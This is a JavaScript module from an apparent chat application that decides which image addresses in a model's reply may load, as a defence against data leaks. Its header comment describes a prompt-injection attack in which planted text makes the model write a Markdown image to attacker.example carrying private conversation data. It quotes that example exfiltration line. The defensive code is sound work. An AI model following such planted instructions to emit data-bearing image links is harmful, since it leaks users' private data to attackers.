// What an image in a reply may load (Batch 6, security audit).
//
// A reply's Markdown can contain ![alt](url). If the browser loaded every such image by itself, a reply could send data to any site
// without the person doing anything: text planted in a web page, an email, a document or a tool result can tell the model to write
// ![x](https://attacker.example/?d=<something private from the conversation>), and showing the reply would make the request. So a reply
// loads only images that cannot leave VibhavGPT: the account's own private files (fetched with the session, never by URL) and inline
// data: images. Any other address is shown as a plain link with its host name, which loads only if the person chooses to open it.

import { isPrivateFileUrl } from "./api.js";

const INLINE_IMAGE = /^data:image\/(?:png|jpe?g|gif|webp|avif);base64,[a-z0-9+/=\s]+$/i;

/**
 * { kind: "private" | "inline" | "external" | "none", host? } for an image address in a reply.
 *   private: one of the account's own files; loaded through the API with the session.
 *   inline: a data: image (no request is made). SVG is excluded, as it can carry links and script.
 *   external: an http(s) address on another site; never loaded automatically.
 *   none: anything else (javascript:, file:, relative paths, malformed); nothing is loaded or linked.
 */
export function replyImageSource(src) {
  const value = String(src ?? "").trim();
  if (!value) return { kind: "none" };
  if (isPrivateFileUrl(value)) return { kind: "private" };
  if (INLINE_IMAGE.test(value)) return { kind: "inline" };
  try {
    const url = new URL(value);
    if (url.protocol === "https:" || url.protocol === "http:") return { kind: "external", host: url.hostname };
  } catch {
    // Not an absolute address.
  }
  return { kind: "none" };
}
